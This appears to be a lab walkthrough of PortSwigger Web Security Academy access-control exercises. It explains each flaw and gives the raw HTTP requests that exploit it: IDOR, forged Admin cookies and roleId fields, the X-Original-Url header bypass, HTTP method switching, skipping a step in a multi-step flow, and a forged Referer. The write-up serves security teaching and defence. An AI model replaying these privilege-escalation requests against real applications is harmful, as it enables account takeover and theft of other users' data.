# Access Control - PortSwigger Web Security Academy

![Access Control](images/overview/access-control.png)

﷽

## Concept

Every protected page stands behind a door, and access control is the bouncer working each one, checking a mental list: is this user allowed to do this, right now? The bug is never that the bouncer is malicious. It is that the bouncer is missing at the back door, or checking a list the visitor handed over, or stationed only at the entrance while a side staircase - one step of a multi-step flow - waves everyone through unchecked.

Vertical access control separates roles (user from admin). Horizontal separates peers from each other's data. Context-dependent checks lean on state besides identity - a Referer, a previous step - and state can be borrowed.

The classic holes all rhyme: admin functionality with no bouncer at all. A role or user ID taken from a request parameter, so the visitor simply announces who they are. IDOR, where swapping an object ID walks you into someone else's files. And the forgotten check at step three of four.

Fix: the bouncer works server-side, on every request and every step, refusing by default. Hiding behind unpredictable IDs only hopes nobody guesses - a check hopes for nothing.

---

---

<details>
<summary>1. Unprotected admin functionality</summary>

**Screenshots:**

![Lab page](images/01-unprotected-admin-functionality/01-page.png)
![Burp HTTP history GET /robots.txt](images/01-unprotected-admin-functionality/02-burp-proxy.png)
![Burp Repeater robots.txt reveals /administrator-panel](images/01-unprotected-admin-functionality/03-burp-robots.png)
![Burp Repeater GET /administrator-panel shows Users](images/01-unprotected-admin-functionality/04-burp-admin-panel.png)
![Burp Repeater GET /administrator-panel/delete?username=carlos](images/01-unprotected-admin-functionality/05-burp-delete.png)
![User deleted successfully](images/01-unprotected-admin-functionality/06-completed.png)

The admin panel had no authorization check at all. Knowing its path was enough to access it.

`robots.txt` discloses `/administrator-panel`. Requesting it reveals the admin interface with a user list including `carlos`.

A direct `GET` to the delete endpoint removes the victim:

```
GET /administrator-panel/delete?username=carlos HTTP/1.1
Host: <lab-id>.web-security-academy.net
```

The server responds `302 Found` redirecting back to `/administrator-panel`, and the user list no longer contains `carlos`.



Root cause: Admin panel has no authorization check at all; knowing its path is enough to access and use it.
</details>

---

<details>
<summary>2. Unprotected admin functionality with unpredictable URL</summary>

**Screenshots:**

![Lab page admin panel with unpredictable URL](images/02-unprotected-admin-unpredictable-url/01-page.png)
![View source JS leaks admin panel URL var isAdmin](images/02-unprotected-admin-unpredictable-url/02-js-source.png)
![Admin panel Users wiener & carlos](images/02-unprotected-admin-unpredictable-url/03-admin-panel.png)
![User deleted successfully](images/02-unprotected-admin-unpredictable-url/04-completed.png)

The page source leaks the admin panel path to every visitor. The HTML contains a script that conditionally adds an "Admin panel" link:

```
<!--LAB_HEADER_END-->
<div theme="">
    <section class="maincontainer">
        <div class="container is-page">
            <header class="navigation-header">
                <section class="top-links">
                    <a href=/>Home</a><p>|</p>
                    <script>
var isAdmin = false;
if (isAdmin) {
   var topLinksTag = document.getElementsByClassName("top-links")[0];
   var adminPanelTag = document.createElement('a');
   adminPanelTag.setAttribute('href', '/admin-jufne8');
   adminPanelTag.innerText = 'Admin panel';
   topLinksTag.append(adminPanelTag);
   var pTag = document.createElement('p');
   pTag.innerText = '|';
   topLinksTag.appendChild(pTag);
}
</script>
```

The leaked path is `/admin-jufne8`. Obscurity is not authorization - the URL is unpredictable but the panel itself performs no authorization check.

Requesting `/admin-jufne8` returns the admin interface showing users `wiener` and `carlos`. Deleting `carlos`:

```
GET /admin-jufne8/delete?username=carlos HTTP/1.1
Host: <lab-id>.web-security-academy.net
```



Root cause: Admin panel URL leaked in client-side JavaScript; the panel itself performs no authorization check. Obscurity is not authorization.
</details>

---

<details>
<summary>3. User role controlled by request parameter</summary>

**Screenshots:**

![Login page login as wiener](images/03-user-role-request-parameter/01-login.png)
![Burp HTTP history my-account with Admin=false cookie](images/03-user-role-request-parameter/02-burp-proxy.png)
![GET /admin with Admin=false Admin interface only available](images/03-user-role-request-parameter/03-admin-denied.png)
![Burp Repeater change cookie to Admin=true](images/03-user-role-request-parameter/04-burp-repeater.png)
![Burp Repeater resend request with Admin=true](images/03-user-role-request-parameter/05-burp-repeater-2.png)
![Burp Show response in browser dialog](images/03-user-role-request-parameter/06-response-browser.png)
![Browser Admin interface only available if logged in as an administrator](images/03-user-role-request-parameter/07-admin-denied-2.png)
![Admin panel GET /admin returns 200 Users list](images/03-user-role-request-parameter/08-admin-panel.png)
![Delete carlos attempt Admin=false returns 401 Unauthorized](images/03-user-role-request-parameter/09-burp-request.png)
![delete carlos with Admin=true](images/03-user-role-request-parameter/10-completed.png)

The server trusts a client-supplied role flag instead of deriving the role from the session. The `Admin` cookie controls access to `/admin`.

Login as `wiener:peter`. The session cookie includes `Admin=false`. Requesting `/admin` with `Admin=false` returns `401 Unauthorized` with "Admin interface only available if logged in as an administrator".

Changing the cookie to `Admin=true` grants access:

```
GET /admin HTTP/1.1
Host: <lab-id>.web-security-academy.net
Cookie: session=<wiener's session>; Admin=true
```

The server responds `200 OK` and returns the admin panel with the user list. Deleting `carlos`:

```
GET /admin/delete?username=carlos HTTP/1.1
Host: <lab-id>.web-security-academy.net
Cookie: session=<wiener's session>; Admin=true
```



Root cause: Server trusts a client-supplied role flag instead of deriving the role from the session.
</details>

---

<details>
<summary>4. User role can be modified in user profile</summary>

**Screenshots:**

![Login page login as wiener](images/04-user-role-modifiable-profile/01-login.png)
![Burp HTTP history GET /admin returns 401](images/04-user-role-modifiable-profile/02-burp-proxy.png)
![Burp HTTP history login & my-account flow](images/04-user-role-modifiable-profile/03-burp-history.png)
![Burp Repeater POST /my-account/change-email with roleid:1](images/04-user-role-modifiable-profile/04-change-email.png)
![Admin panel Users wiener & carlos](images/04-user-role-modifiable-profile/05-admin-panel.png)
![User deleted successfully](images/04-user-role-modifiable-profile/06-completed.png)
![Burp Repeater change-email with roleid:2 privilege escalation](images/04-user-role-modifiable-profile/07-burp-request.png)

The profile-update endpoint accepts a role field from the client and applies it without an authorization check.

Login as `wiener:peter`. The `POST /my-account/change-email` request accepts a `roleId` parameter. Submitting `roleId=2` (administrative role) escalates `wiener` to admin:

```
POST /my-account/change-email HTTP/1.1
Host: <lab-id>.web-security-academy.net
Cookie: session=<wiener's session>
Content-Type: application/x-www-form-urlencoded

email=wiener%40normal-user.net&roleId=2
```

The server applies the role change. Accessing `/admin` now returns `200 OK` showing users `wiener` and `carlos`. Deleting `carlos`:

```
GET /admin/delete?username=carlos HTTP/1.1
Host: <lab-id>.web-security-academy.net
Cookie: session=<wiener's session>
```



Root cause: Profile-update endpoint accepts a roleId field from the client and applies it without an authorization check.
</details>

---

<details>
<summary>5. User ID controlled by request parameter</summary>

**Screenshots:**

![Login page login as wiener](images/05-user-id-request-parameter/01-login.png)
![My Account wiener's own API key baseline](images/05-user-id-request-parameter/02-my-account-wiener.png)
![Burp Repeater GET /my-account?id=carlos returns carlos](images/05-user-id-request-parameter/03-burp-idor.png)
![My Account wiener account page email form](images/05-user-id-request-parameter/04-my-account.png)
![carlos API key obtained](images/05-user-id-request-parameter/05-completed.png)

The server returns whichever account the client asks for, without checking that the session owns that ID. This is horizontal privilege escalation via IDOR.

Login as `wiener:peter`. The account page at `/my-account?id=wiener` shows `wiener`'s API key. Changing the parameter to `carlos` returns `carlos`'s data:

```
GET /my-account?id=carlos HTTP/1.1
Host: <lab-id>.web-security-academy.net
Cookie: session=<wiener's session>
```

The response contains `carlos`'s API key — horizontal IDOR confirmed.



Root cause: Server returns whichever account the client asks for without checking that the session owns that ID (horizontal privilege escalation via IDOR).
</details>

---

<details>
<summary>6. User ID controlled by request parameter, with unpredictable user IDs</summary>

**Screenshots:**

![Login page login as wiener](images/06-user-id-unpredictable/01-login.png)
![My Account wiener's API key baseline](images/06-user-id-unpredictable/02-my-account-wiener.png)
![Blog post find carlos's post](images/06-user-id-unpredictable/03-blog-post.png)
![Blog search for carlos's GUID](images/06-user-id-unpredictable/04-blog-search-carlos.png)
![Burp HTTP history GET /blogs?userId=<carlos GUID>](images/06-user-id-unpredictable/05-burp-blogs.png)
![Burp HTTP history GET /my-account?id=<wiener GUID>](images/06-user-id-unpredictable/06-burp-myaccount.png)
![Burp Repeater my-account with wiener's GUID](images/06-user-id-unpredictable/07-burp-repeater-wiener.png)
![Burp Repeater my-account with carlos's GUID returns carlos API key](images/06-user-id-unpredictable/08-burp-repeater-carlos.png)
![My Account submit carlos API key Answer field](images/06-user-id-unpredictable/09-submit-solution.png)
![my-account after submit](images/06-user-id-unpredictable/10-completed.png)

Unpredictable IDs only help while they stay secret. The GUID was disclosed elsewhere (in a blog post by `carlos`), and ownership was still never checked.

Login as `wiener:peter`. Find `carlos`'s blog post and extract `carlos`'s GUID. Request `/my-account?id=<carlos-GUID>`:

```
GET /my-account?id=<carlos-GUID> HTTP/1.1
Host: <lab-id>.web-security-academy.net
Cookie: session=<wiener's session>
```

The response returns `carlos`'s account data including the API key — unpredictable ID does not prevent IDOR.



Root cause: Ownership never checked even though IDs are unpredictable; the GUID was disclosed elsewhere and used directly.
</details>

---

<details>
<summary>7. User ID controlled by request parameter with data leakage in redirect</summary>

**Screenshots:**

![Login page login as wiener](images/07-user-id-data-leak-redirect/01-login.png)
![My Account wiener's API key baseline](images/07-user-id-data-leak-redirect/02-my-account-wiener.png)
![Burp HTTP history login & my-account](images/07-user-id-data-leak-redirect/03-burp-proxy.png)
![Burp Repeater GET /my-account?id=carlos leaks data in redirect](images/07-user-id-data-leak-redirect/04-burp-idor-redirect.png)
![My Account submit carlos API key Answer field](images/07-user-id-data-leak-redirect/05-submit-solution.png)
![my-account after submit](images/07-user-id-data-leak-redirect/06-completed.png)

The redirect chain itself leaked the victim's account data to an unauthenticated owner check that never ran.

Login as `wiener:peter`. Request `/my-account?id=carlos` - the server follows an internal redirect that includes `carlos`'s API key in the response before the access-control check runs:

```
GET /my-account?id=carlos HTTP/1.1
Host: <lab-id>.web-security-academy.net
Cookie: session=<wiener's session>
```

The response body contains `carlos`'s API key in the redirect location or body — data leaked before access check runs.



Root cause: Redirect chain leaks victim's account data before the access-control check runs.
</details>

---

<details>
<summary>8. User ID controlled by request parameter with password disclosure</summary>

**Screenshots:**

![Login page login as wiener](images/08-user-id-password-disclosure/01-login.png)
![My Account wiener with password field](images/08-user-id-password-disclosure/02-my-account-wiener.png)
![View source my-account change-email form](images/08-user-id-password-disclosure/03-view-source.png)
![My Account administrator view source password disclosed](images/08-user-id-password-disclosure/04-account-administrator.png)
![My Account /my-account?id=administrator](images/08-user-id-password-disclosure/05-my-account-administrator.png)
![Login page login as administrator](images/08-user-id-password-disclosure/06-login-administrator.png)
![My Account administrator update password](images/08-user-id-password-disclosure/07-account-administrator-2.png)
![Admin panel Users wiener & carlos](images/08-user-id-password-disclosure/08-admin-panel.png)
![password disclosure](images/08-user-id-password-disclosure/09-completed.png)

Horizontal access to another account's page exposed that account's password in client-visible markup.

Login as `wiener:peter`. Inspect the source of `/my-account?id=wiener` - the change-email form contains a hardcoded password for `wiener` (`wiener:peter`). Then request `/my-account?id=administrator`:

```
GET /my-account?id=administrator HTTP/1.1
Host: <lab-id>.web-security-academy.net
Cookie: session=<wiener's session>
```

The response source discloses `administrator`'s password. Log in as `administrator`, access the admin panel, and delete `carlos`:

```
GET /admin/delete?username=carlos HTTP/1.1
Host: <lab-id>.web-security-academy.net
Cookie: session=<administrator's session>
```



Root cause: Horizontal access to another account's page exposes that account's password in client-visible markup.
</details>

---

<details>
<summary>9. Insecure direct object references</summary>

**Screenshots:**

![Live chat start conversation with Hal Pline](images/09-insecure-direct-object-references/01-live-chat.png)
![Burp HTTP history GET /download-transcript/2.txt](images/09-insecure-direct-object-references/02-burp-history.png)
![Transcript 2.txt own chat log](images/09-insecure-direct-object-references/03-transcript-2.png)
![Enumerate /download-transcript/4.txt 400 No transcript](images/09-insecure-direct-object-references/04-transcript-4-no-transcript.png)
![Transcript 1.txt carlos password disclosed](images/09-insecure-direct-object-references/05-transcript-1-password.png)
![Login page login as carlos](images/09-insecure-direct-object-references/06-login-carlos.png)
![logged in as carlos](images/09-insecure-direct-object-references/07-completed.png)

Transcript filenames were predictable sequential numbers and ownership was never checked - classic IDOR.

Open the live chat and send a message to `Hal Pline`. The transcript download request is `GET /download-transcript/2.txt`, returning your own chat log. Enumerating filenames: `/download-transcript/4.txt` returns `400 "No transcript"`, but `/download-transcript/1.txt` returns `carlos`'s password (`n3ifhaceflodiuodvsco`).

```
GET /download-transcript/1.txt HTTP/1.1
Host: <lab-id>.web-security-academy.net
```

Log out, then log in as `carlos` with the disclosed password.



Root cause: Predictable sequential object identifiers; ownership never checked when serving the referenced object.
</details>

---

<details>
<summary>10. URL-based access control can be circumvented</summary>

**Screenshots:**

![Burp Repeater X-Original-URL: /admin bypass](images/10-url-based-access-control-bypass/01-burp-repeater.png)
![Response body access denied](images/10-url-based-access-control-bypass/02-access-denied.png)
![Response body access denied retry](images/10-url-based-access-control-bypass/03-access-denied-2.png)
![Admin panel Users wiener & carlos bypass successful](images/10-url-based-access-control-bypass/04-admin-panel.png)
![Final state after URL-based access control bypass](images/10-url-based-access-control-bypass/05-completed.png)

Two components disagree on which URL was being requested. The check and the execution read different headers, so supplying `X-Original-Url: /admin` tricks the access-control check while the backend processes the admin path.

Direct request to `/admin/delete?username=carlos` is blocked:

```
GET /admin/delete?username=carlos HTTP/1.1
Host: <lab-id>.web-security-academy.net
```
Response: `403 Forbidden` - "access denied"

Bypass using the forged header:

```
GET /?username=carlos HTTP/1.1
Host: <lab-id>.web-security-academy.net
X-Original-Url: /admin/delete
```

The check sees the root path `/` (allowed), but the backend executes `/admin/delete` and removes `carlos`, returning `302 Found` redirecting to `/admin`.



Root cause: Two components disagree on which URL was requested; the check reads one header while the backend processes another.
</details>

---

<details>
<summary>11. Method-based access control can be circumvented</summary>

**Screenshots:**

![Login page login as administrator](images/11-method-based-access-control-bypass/01-login-administrator.png)
![My Account administrator logged in](images/11-method-based-access-control-bypass/02-account-administrator.png)
![Burp HTTP history GET /admin & POST /admin-roles](images/11-method-based-access-control-bypass/03-burp-proxy.png)
![Login page login as wiener](images/11-method-based-access-control-bypass/04-login-wiener.png)
![My Account wiener with session cookie](images/11-method-based-access-control-bypass/05-account-wiener.png)
![Burp Repeater POST /admin-roles request](images/11-method-based-access-control-bypass/06-burp-repeater.png)
![Burp Repeater GET /admin-roles?username=wiener&action=upgrade 302](images/11-method-based-access-control-bypass/07-burp-upgrade.png)
![wiener promoted to admin My Account](images/11-method-based-access-control-bypass/08-completed.png)
![admin panel accessible](images/11-method-based-access-control-bypass/09-completed-admin-panel.png)

Authorization was bound to the expected HTTP method. Changing the method skipped the check while the action still executed.

Login as `administrator:admin`, then upgrade `carlos` to confirm the `/admin-roles` endpoint works with `POST`. Capture `wiener`'s session cookie after logging in as `wiener:peter`.

Replay the upgrade as `wiener` using `GET` instead of `POST`:

```
GET /admin-roles?username=wiener&action=upgrade HTTP/1.1
Host: <lab-id>.web-security-academy.net
Cookie: session=<wiener's session>
```

The server responds `302 Found` and promotes `wiener` to administrator. `wiener` can now access the admin panel.



Root cause: Authorization bound to the expected HTTP method; changing the method skips the check while the action still executes.
</details>

---

<details>
<summary>12. Multi-step process with no access control on one step</summary>

**Screenshots:**

![Login page login as administrator](images/12-multi-step-no-access-control/01-login-administrator.png)
![My Account administrator logged in](images/12-multi-step-no-access-control/02-my-account-administrator.png)
![Admin panel Users list carlos Upgrade user](images/12-multi-step-no-access-control/03-admin-panel-users.png)
![Admin panel Are you sure confirmation step](images/12-multi-step-no-access-control/04-confirm-upgrade.png)
![Burp HTTP history POST /admin-roles action=upgrade&confirmed=true&username=carlos](images/12-multi-step-no-access-control/05-burp-admin-roles-request.png)
![Login page login as wiener](images/12-multi-step-no-access-control/06-login-wiener.png)
![My Account wiener logged in](images/12-multi-step-no-access-control/07-my-account-wiener.png)
![Repeater replay POST /admin-roles with username=wiener](images/12-multi-step-no-access-control/08-repeater-upgrade-wiener.png)
![wiener promoted to administrator](images/12-multi-step-no-access-control/09-completed.png)

Only the intermediate step checked authorization. Jumping straight to the final step skipped every check.

Login as `administrator:admin`, open the admin panel, and click "Upgrade user" on `carlos`. The app shows a confirmation step ("Are you sure? Yes"). Inspecting Burp history reveals the final request: `POST /admin-roles` with body `action=upgrade&confirmed=true&username=carlos`.

Log out, log in as `wiener:peter`, and send the final step directly, skipping the confirmation step:

```
POST /admin-roles HTTP/1.1
Host: <lab-id>.web-security-academy.net
Cookie: session=<wiener's session>
Content-Type: application/x-www-form-urlencoded

action=upgrade&confirmed=true&username=wiener
```

The server processes the upgrade without checking that `wiener`'s session authorized it. `wiener` is now an administrator.



Root cause: Only an intermediate step checked authorization; jumping straight to the final step skips every check.
</details>

---

<details>
<summary>13. Referer-based access control</summary>

**Screenshots:**

![Login page login as administrator](images/13-referer-based-access-control/01-login-administrator.png)
![My Account administrator logged in](images/13-referer-based-access-control/02-my-account-administrator.png)
![Admin panel Users list carlos](images/13-referer-based-access-control/03-admin-panel-users.png)
![Burp HTTP history GET /admin-roles?username=carlos&action=upgrade Referer-based](images/13-referer-based-access-control/04-burp-referer-request.png)
![Login page login as wiener](images/13-referer-based-access-control/05-login-wiener.png)
![My Account wiener logged in](images/13-referer-based-access-control/06-my-account-wiener.png)
![Burp HTTP history my-account?id=wiener with Referer header](images/13-referer-based-access-control/07-burp-wiener-referer.png)
![Repeater GET /admin-roles?username=wiener&action=upgrade with Referer /admin](images/13-referer-based-access-control/08-repeater-upgrade-wiener.png)
![wiener promoted to administrator](images/13-referer-based-access-control/09-completed.png)

The `Referer` header is fully client-controlled. Using it as an authorization signal lets any client forge the "expected" context.

Login as `administrator:admin`, inspect the upgrade request: `GET /admin-roles?username=carlos&action=upgrade`. Access is enforced by checking the `Referer` header.

Log out, log in as `wiener:peter`, and replay the request with a forged `Referer`:

```
GET /admin-roles?username=wiener&action=upgrade HTTP/1.1
Host: <lab-id>.web-security-academy.net
Cookie: session=<wiener's session>
Referer: https://<lab-id>.web-security-academy.net/admin
```

The flawed access control only checks the `Referer`, sees `/admin`, and grants the upgrade. `wiener` is now an administrator.



Root cause: Referer header is fully client-controlled; using it as an authorization signal lets any client forge the expected context.
</details>